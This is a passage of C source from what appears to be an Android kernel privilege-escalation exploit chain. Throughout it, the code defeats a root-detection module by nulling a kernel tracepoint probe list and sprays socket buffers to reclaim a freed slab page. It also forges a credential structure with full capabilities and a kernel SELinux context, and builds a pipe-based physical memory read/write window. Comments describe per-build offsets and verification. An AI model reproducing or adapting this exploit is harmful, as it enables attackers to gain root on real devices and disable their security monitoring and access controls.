 *   - A zero write to `thread_info.flags`@0x00 clears every TIF_* bit at once.
 *
 * The chain does not need either write.  vr.ko hooks android_rvh_commit_creds
 * to tag any task that acquires min(uid,euid,suid,fsuid)==0 and kills it from
 * its sys_exit probe.  The 98260 credential switch happens on a kworker, so
 * the module load itself is exempt; what dies is the *userspace* root child
 * that later forks.  One NULL store to __tracepoint_sys_exit.funcs disables
 * every sys_exit probe for the rest of this boot, without touching any task
 * field.  Doing only this was verified end-to-end on a 6.6.89 build; the
 * two extra writes were not verified on any build.
 *
 * Fail-closed caveat: 98260 gives us an arbitrary *write*, not a read, so unlike
 * the LKM we cannot read back tp->name to confirm the layout before writing. The
 * G_TP_FUNCS_OFF choice is therefore verified offline only -- twice, from BTF and
 * from the Image itself (the qword at +0x00 resolves to the literal string
 * "sys_exit", and the funcs slot is the only NULL callback).  Re-derive it per
 * build: the member list grows between releases (6.6 inserted `probestub` before
 * `regfunc`, moving funcs from +0x40 to +0x48).  A wrong offset here would
 * corrupt an unrelated kernel pointer, so this is the one place in the chain
 * where an offset error is not merely "the plant missed".
 */
/* Read the handful of symbols the chain needs straight out of
 * /proc/kallsyms.  Masked addresses (all zeros) are treated as absent. */
static void read_kallsyms(void)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    char line[256];
    char name[160];
    unsigned long long a;
    char t;

    if (!f)
    {
        logf("[ksym] /proc/kallsyms unavailable\n");
        return;
    }
    while (fgets(line, sizeof(line), f))
    {
        if (sscanf(line, "%llx %c %159s", &a, &t, name) != 3 || !a)
            continue;
        if (!strcmp(name, "_text") && !g_text_runtime)
            g_text_runtime = a;
        else if (!strcmp(name, "__tracepoint_sys_exit") && !g_tp_runtime)
            g_tp_runtime = a;
        else if (!strcmp(name, "selinux_state") && !g_selinux_runtime)
            g_selinux_runtime = a;
        else if (!strcmp(name, "root_user") && !g_root_user_rt)
            g_root_user_rt = a;
        else if (!strcmp(name, "init_user_ns") && !g_init_user_ns_rt)
            g_init_user_ns_rt = a;
        else if (!strcmp(name, "init_ucounts") && !g_init_ucounts_rt)
            g_init_ucounts_rt = a;
        else if (!strcmp(name, "init_groups") && !g_init_groups_rt)
            g_init_groups_rt = a;
        else if (!strcmp(name, "init_cred") && !g_init_cred_rt)
            g_init_cred_rt = a;
    }
    fclose(f);
    logf("[ksym] _text=%#llx tp_sys_exit=%#llx selinux_state=%#llx\n",
         g_text_runtime, g_tp_runtime, g_selinux_runtime);
    if (g_init_user_ns_rt)
        logf("[ksym] rt ru=%#llx ns=%#llx uc=%#llx gi=%#llx cred=%#llx\n",
             g_root_user_rt, g_init_user_ns_rt, g_init_ucounts_rt,
             g_init_groups_rt, g_init_cred_rt);
}

static int defeat_vr(unsigned long long task, unsigned char *raw)
{
    (void)task;
    (void)raw;

    {
        unsigned long long tp = 0;

        if (g_tp_runtime)
            tp = g_tp_runtime;              /* kallsyms: absolute */
        else if (g_tp_link && g_slide)
            tp = g_tp_link + g_slide;       /* staged table + slide */
        else if (g_static_ok && g_slide)
            tp = TP_STATIC + g_slide;       /* profile + measured slide */
        if (!tp)
        {
            logf("[-] vr: no __tracepoint_sys_exit address for this build\n");
            return -1;
        }
        logf("[+] vr: nulling __tracepoint_sys_exit.funcs at %#llx\n",
             tp + G_TP_FUNCS_OFF);
        /* Always write the absolute address computed above.  A relative
         * target here silently kept TP_STATIC (the profile's) for the
         * per-build-table path, aiming the write at the wrong address on
         * every build whose profile does not match. */
        g_rel_mode = 2;
        g_rel_abs = tp + G_TP_FUNCS_OFF;
    }
    if (stage_write_retry(0, 0, "vr_sys_exit_funcs", raw, 3, NULL))
    {
        logf("[-] vr: sys_exit.funcs write failed\n");
        g_rel_mode = 0;
        return -1;
    }
    g_rel_mode = 0;
    logf("[+] vr: sys_exit probe list neutralized\n");
    return 0;
}


#define SPRAY_THREADS 8
#define SPRAY_SOCKS 3072
#define SPRAY_PRE 2000
#define SPRAY_POST 10000
static _Atomic int g_burst, g_burst2, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst) && !atomic_load(&g_stop_spray))
        sched_yield();
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)send(g_pool[k][0], a->payload, SOCKBUF, MSG_DONTWAIT);
        w++;
        if ((w & 0x1f) == 0)
            usleep(100);
    }
    /* Phase 2 is released when the parent sees the victim page free. */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)send(g_pool[k][0], a->payload, SOCKBUF, MSG_DONTWAIT);
        w++;
        if ((w & 0x1f) == 0)
            usleep(20);
    }
    return NULL;
}

/* T and its VM helpers live in a private process group. PDEATHSIG is wrong
 * here: the creating thread can die during execve while the helpers must keep
 * racing. The controller cleans the whole group only after T reaches a terminal
 * plant state. */
static void kill_target_group(pid_t target)
{
    if (target > 0)
        (void)!kill(-target, SIGKILL);
}
static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0)
    {
        if (setpgid(0, 0))
            _exit(116);
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    g_timer_go_w = timer_go[1];
    logf("[t] plant%d begin %ld\n", tag, now_ms() - g_t0);
    long t_pw = now_ms();
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        kill_target_group(T);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    logf("[t] plant%d ready %ld\n", tag, now_ms() - t_pw);
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");
    logf("[t] plant%d armed %ld\n", tag, now_ms() - t_pw);

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        kill_target_group(T);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            kill_target_group(T);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        kill_target_group(T);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    if (g_static_ok)
        g_slide = site0 -
                  (g_timer_site_kind ? STATIC_TIMER_SITE_2 : STATIC_TIMER_SITE);
    else if (!g_text_runtime)
    {
        /* do_timer_create lives below 2 MiB in the 6.1 text layout and
         * KASLR slides are 2 MiB aligned, so the call site's low 21 bits
         * ARE its link offset: recompute the link address from them. */
        unsigned long long link =
            0xffffffc008000000ULL + (site0 & 0x1fffffULL);

        g_slide = site0 - link;
        logf("[slide] derived=%#llx from timer site %#llx\n",
             g_slide, site0);
    }
    /* otherwise keep the kallsyms-derived slide, if read_kallsyms() got one */

    /* KASLR text slides are 2 MiB aligned and well under 16 GiB.  An
     * implausible value means the captured call site belongs to another
     * build (low21 collision); stop before any write. */
    if (g_slide && ((g_slide & 0x1fffffULL) || g_slide > 0x8000000000ULL))
    {
        logf("[-] plant%d implausible slide %#llx (site=%#llx); refusing\n",
             tag, g_slide, site0);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        kill_target_group(T);
        return;
    }
    if (g_rel_mode == 2)
        target = g_rel_abs;
    else if (g_rel_mode)
        target = g_rel_static + g_slide + g_rel_off;

    {
        size_t off = (size_t)((V & 0x1fff) + G_TIMER_NODE_OFF);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            kill_target_group(T);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long *c = (unsigned long long *)(payload + off);
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + 0xb0 > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                kill_target_group(T);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + 0xb0 <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                kill_target_group(T);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + G_TIMER_NODE_OFF, target);
            /* c[0]=A (usage), c[1]=uid/gid will be dirtied by rb erase,
             * c[2]=suid/sgid = target, both fixed by later zero plants. */
            c[3] = 0; /* euid/egid */
            c[4] = 0; /* fsuid/fsgid */
            c[5] = 0; /* securebits */
            /* cap_* and the refcounted sub-objects move between builds: this
             * image puts cap_* at 0x2c/0x34/... while a KASAN-built 6.6 image
             * starts them at 0x30/0x38/... (the anon union gains a 4-byte
             * pad).  Writing one word early leaves cap_inheritable invalid and
             * execve() returns EINVAL before ksud can run, so re-derive these
             * from BTF for every new build rather than copying them over. */
            *(unsigned long long *)(payload + off + G_CAP_INH) = G_FULLCAP;
            *(unsigned long long *)(payload + off + G_CAP_PERM) = G_FULLCAP;
            *(unsigned long long *)(payload + off + G_CAP_EFF) = G_FULLCAP;
            *(unsigned long long *)(payload + off + G_CAP_BSET) = G_FULLCAP;
            *(unsigned long long *)(payload + off + G_CAP_AMB) = G_FULLCAP;
            *(unsigned long long *)(payload + off + G_CRED_SECURITY) =
                page + blob; /* security */
            /* Prefer the external table's symbols (any build) over the
             * profile constants; the slide is already known here. */
            *(unsigned long long *)(payload + off + G_CRED_USER) =
                g_root_user_rt ? g_root_user_rt
                    : (g_root_user_link
                           ? g_root_user_link + g_slide
                           : (g_static_ok ? ROOT_USER_STATIC + g_slide : 0));
            *(unsigned long long *)(payload + off + G_CRED_USER_NS) =
                g_init_user_ns_rt ? g_init_user_ns_rt
                    : (g_init_user_ns_link
                           ? g_init_user_ns_link + g_slide
                           : (g_static_ok ? INIT_USER_NS_STATIC + g_slide : 0));
            *(unsigned long long *)(payload + off + G_CRED_UCOUNTS) =
                g_init_ucounts_rt ? g_init_ucounts_rt
                    : (g_init_ucounts_link
                           ? g_init_ucounts_link + g_slide
                           : (g_static_ok ? INIT_UCOUNTS_STATIC + g_slide : 0));
            *(unsigned long long *)(payload + off + G_CRED_GROUP_INFO) =
                g_init_groups_rt ? g_init_groups_rt
                    : (g_init_groups_link
                           ? g_init_groups_link + g_slide
                           : (g_static_ok ? INIT_GROUPS_STATIC + g_slide : 0));
            *(unsigned int *)(payload + blob + G_SELINUX_BLOB_OFF) =
                G_SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + G_SELINUX_BLOB_OFF + 4) =
                G_SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else if (mode == 3)
        {
            /* pipe-physrw word write: store g_rel_word at target.  The
             * payload page carries the same fake-parent/target pair; only
             * the stored word differs from the zero mode. */
            build_payload(payload, off, g_rel_word, target);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/32 base=%#llx\n",
             tag, V, V + G_TIMER_NODE_OFF, pfn, slab_pfn, g_slide, nrec, slab_own,
             g_base);
        logf("[t] plant%d capture %ld\n", tag, now_ms() - t_pw);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    /*
     * Release the race without spray CPU contention; V is already captured,
     * so the burst can start immediately after the zombie appears.
     */
    logf("[+] plant%d spray threads up\n", tag);
    logf("[t] plant%d spray %ld\n", tag, now_ms() - t_pw);
    if (g_timer_go_w >= 0)
    {
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }
    logf("[+] plant%d go sent, waiting zombie\n", tag);
    logf("[t] plant%d go %ld\n", tag, now_ms() - t_pw);

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        logf("[t] plant%d zombie-wait %ld (none)\n", tag, now_ms() - t_pw);
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        logf("[-] plant%d no zombie; holding child\n", tag);
        kill_target_group(T);
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    logf("[t] plant%d zombie %ld\n", tag, now_ms() - t_pw);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            kill_target_group(T);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        kill_target_group(T);
        g_held++;
        return;
    }
    atomic_store(&g_burst, 1);
    /*
     * Phase 1 is already spraying.  When the victim page is freed, release
     * phase 2 immediately; detecting the free before the allocation would
     * otherwise leave the page to the next caller.
     */
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        if (!free_seen && now_ms() - t1 > 5)
            atomic_store(&g_burst2, 1);
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        kill_target_group(T);
        g_held++;
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    kill_target_group(T);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + G_TIMER_NODE_OFF;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    logf("[t] plant%d end %ld\n", tag, now_ms() - t_pw);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = g_full_shell ? "fullshell" :
                                     (shell_mode ? "shell" :
                                      (g_diag ? "diag" :
                                       (g_fake_stage ? "fake" : "verify")));
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                char pcenv[1024];
                const char *pcg = getenv("PAYLOAD_CMD");
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin",
                                    pcenv, NULL};
                char *const epk[] = {(char *)"PATH=/system/bin:/system/xbin",
                                     (char *)"IC_EXEC_PAYLOAD=1", pcenv, NULL};

                /* The child re-execs this binary with a custom environment,
                 * so PAYLOAD_CMD (safe mode + proof) has to be forwarded
                 * explicitly; IC_EXEC_PAYLOAD marks the ksu endgame. */
                snprintf(pcenv, sizeof(pcenv), "PAYLOAD_CMD=%s",
                         pcg && *pcg ? pcg : "");
                logf("[leak] child exec pid=%d uid=%d\n", getpid(),
                     getuid());
                execve("/proc/self/exe", av, g_exec_payload ? epk : ep);
                logf("[-] leak child exec failed errno=%d\n", errno);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        /* Wait for the child's hello instead of sleeping a fixed 50 ms.  The
         * hello is written after execve(), so by then the exec cred
         * allocation is in the ring whatever the scheduling latency on this
         * CPU.  The fixed window was observed to close before the child had
         * even reached execve (R=0 on every attempt while task_recs=1, i.e.
         * the fork allocation made it and the exec one did not) on a busy
         * little core.  The ring holds ~16 MiB per CPU, so a late hello costs
         * nothing but a slightly longer window. */
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};
            int pr = poll(&pf, 1, HELLO_WAIT_MS);
            ssize_t hr = pr > 0 ? read(st[0], &hello, sizeof(hello)) : -1;

            if (hr != (ssize_t)sizeof(hello))
                logf("[leak] child=%d hello not received (poll=%d read=%zd;"
                     " exec may have failed)\n", p, pr, hr);
        }
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        /* The table's cred signature found nothing while the exec clearly
         * ran (hello arrived): cred_jar merged with another cache and the
         * trace reports the merged object_size, not sizeof(struct cred)
         * that BTF gave the extractor.  Adopt the unique count==2 cred
         * pair from this very window and rescan before giving up -- same
         * self-healing the timer call site already gets. */
        if (!R && !c && n > 0 && hello == CHILD_HELLO && !g_cred_sig_adopted)
        {
            unsigned long long want = G_CRED_REQ, dreq, dalloc;

            if (discover_cred_signature(raw, (size_t)n, (int)p, &dreq,
                                        &dalloc))
            {
                logf("[cred] table cred_req=%#llx matched 0 records; "
                     "adopting runtime signature req=%#llx alloc=%#llx "
                     "x2 (merged cred_jar)\n", want, dreq, dalloc);
                g_geo.cred_req = dreq;
                g_geo.cred_alloc = dalloc;
                g_cred_sig_adopted = 1;
                c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
                logf("[cred] rescan with the adopted signature: recs=%d "
                     "R=%#llx\n", c, R);
            }
        }
        if (R && (!g_fake_stage || task))
        {
            if (hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
            logf("[cred] child=%d hello=%#x (expected %#x)\n", p, hello,
                 CHILD_HELLO);
        }
        else if (!R && n > 0)
            log_child_alloc_sizes(raw, (size_t)n, (int)p, G_CRED_REQ);
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

/* ---- pipe-physrw window (utilization path: pipe_buffer page re-point) ----
 *
 * The 98260 write primitive stores one 8-byte word per plant (the rb_erase
 * relink).  Re-pointing a pipe's own first buffer at an arbitrary struct
 * page turns a series of one-shot word writes into a userspace read/write
 * window over physical memory: pipe_read copies out of the pointed page and
 * a merged pipe_write (PIPE_BUF_FLAG_CAN_MERGE) appends into it.  The
 * window needs three runtime facts, and the trace machinery already leaks
 * all of them:
 *
 *   pipe_buffer[0] VA -- the kcalloc(bytes_req 0x280) record for this pid,
 *                        written the moment pipe(2) ran
 *   the fill page pfn -- the order-0 page_alloc record for this pid while
 *                        the 4095 magic bytes were staged into the pipe
 *   the linear base   -- g_base (calibrate_base + the per-plant vote)
 *
 * vmemmap is a build constant here: every image this chain targets links at
 * 0xffffffc008000000 (39-bit VA), so
 * VMEMMAP_START = -(1 << (39 - 12 - 1 + 6)) = 0xfffffffc00000000.
 * The magic-byte readback proves the whole chain (bufs VA + pfn + vmemmap
 * + base) before anything is written through the window.
 *
 * Buffer lifetime rules the window must respect:
 *   - never fully drain the buffer (len == 0 releases it, and the release
 *     would put_page() the re-pointed target page), so reads stage
 *     len = 4096 and consume 4095;
 *   - a merged write appends at buf->offset + buf->len and needs
 *     offset + len + chars <= PAGE_SIZE, and chars == 0 when the chunk is
 *     exactly PAGE_SIZE, so write chunks stay <= 4095 and the last byte of
 *     a page gets its own 1-byte chunk;
 *   - the fill page keeps its pipe reference even while bufs[0].page is
 *     re-pointed, so restoring the original pointer before close keeps
 *     the refcount balanced. */
#define PHYSRW_VMEMMAP 0xFFFFFFFC00000000ULL
#define PHYSRW_FILL    4095

struct phys_window
{
    int rfd, wfd;
    unsigned long long bufs;      /* kernel VA of pipe_buffer[0] */
    unsigned long long fill_page; /* struct page * of the magic page */
    unsigned char magic[PHYSRW_FILL];
    unsigned char page[4096];
    unsigned long long vmemmap;
};

static unsigned char physrw_magic_at(size_t i)
{
    return (unsigned char)(i * 7 + 13);
}

/* One mode-3 plant: rb_erase stores `word` at `target`. */
static int physrw_word(unsigned long long target, unsigned long long word,
                       const char *what, unsigned char *raw)
{
    g_rel_word = word;
    return stage_write_retry(target, 3, what, raw, 3, NULL);
}

/* Point pipe_buffer[0]: page pointer, then {offset,len} state. */
static int physrw_point(struct phys_window *w, unsigned long long page_struct,
                        unsigned offset, unsigned len, unsigned char *raw)
{
    if (physrw_word(w->bufs, page_struct, "win_page", raw))
        return -1;
    return physrw_word(w->bufs + 8,
                       (unsigned long long)offset |
                           ((unsigned long long)len << 32),
                       "win_state", raw);
}

/* Read [0,4095) of the pointed page: len stages as 4096 so the 4095-byte
 * read leaves one byte in the buffer (a drained buffer is released). */
static int physrw_read_page(struct phys_window *w,
                            unsigned long long page_struct, unsigned char *raw)
{
    if (physrw_point(w, page_struct, 0, 4096, raw))
        return -1;
    return read(w->rfd, w->page, 4095) == 4095 ? 0 : -1;
}

/* Append len bytes at the pointed page's offset off.  off + len must stay
 * inside one page and len <= 4095 (a PAGE_SIZE chunk has chars == 0 and
 * would allocate a fresh buffer instead of merging). */
static int physrw_write_at(struct phys_window *w,
                           unsigned long long page_struct, unsigned off,
                           const unsigned char *data, unsigned len,
                           unsigned char *raw)
{
    if (physrw_point(w, page_struct, off, 0, raw))
        return -1;
    while (len)
    {
        ssize_t r = write(w->wfd, data, len);

        if (r <= 0)
            return -1;
        data += r;
        len -= (unsigned)r;
    }
    return 0;
}

/* Read a linear-map VA range through the window, one page per re-point. */
static int physrw_read_va(struct phys_window *w, unsigned long long va,
                          unsigned char *out, unsigned len, unsigned char *raw)
{
    while (len)
    {
        unsigned long long pa = va - g_base;
        unsigned long long page_struct = w->vmemmap + ((pa >> 12) << 6);
        unsigned in_page = (unsigned)(pa & 0xfff);
        unsigned chunk = 4096 - in_page;

        if (chunk > len)
            chunk = len;
        if (physrw_read_page(w, page_struct, raw))
            return -1;
